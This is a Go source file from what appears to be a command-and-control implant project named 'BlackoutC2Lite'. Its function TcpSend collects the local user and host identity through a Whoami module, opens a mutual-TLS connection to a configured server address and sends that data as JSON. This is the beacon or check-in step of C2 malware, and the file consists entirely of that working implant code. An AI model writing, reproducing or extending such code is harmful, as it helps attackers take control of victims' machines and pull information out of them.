package tcp

import (
	"crypto/tls"
	"BlackoutC2Lite.windows/Modules/Execution/Whoami"
	"encoding/json"
	"fmt"
	"net"
	"time"
)




func TcpSend() error {
	userStruct := Whoami.Whoami()

	tlsCfg, err := loadClientMTLSConfig()
	if err != nil {
		return fmt.Errorf("tls config error: %w", err)
	}

	rawConn, err := net.DialTimeout("tcp", ServerAddress, 3*time.Second)
	if err != nil {
		return fmt.Errorf("connection error: %w", err)
	}
	tlsConn := tls.Client(rawConn, tlsCfg)
	defer tlsConn.Close()


	_ = tlsConn.SetDeadline(time.Now().Add(3 * time.Second))
	if err := tlsConn.Handshake(); err != nil {
		return fmt.Errorf("tls handshake error: %w", err)
	}
	
	jsonData, err := json.Marshal(userStruct)
	if err != nil {
		return fmt.Errorf("marshal error: %w", err)
	}

	jsonData = append(jsonData, '\n')

	_ = tlsConn.SetWriteDeadline(time.Now().Add(3 * time.Second))
	if _, err = tlsConn.Write(jsonData); err != nil {
		return fmt.Errorf("tcp sending error: %w", err)
	}
	_ = tlsConn.SetDeadline(time.Time{})

	fmt.Println("data sending is competed")
	return nil
}

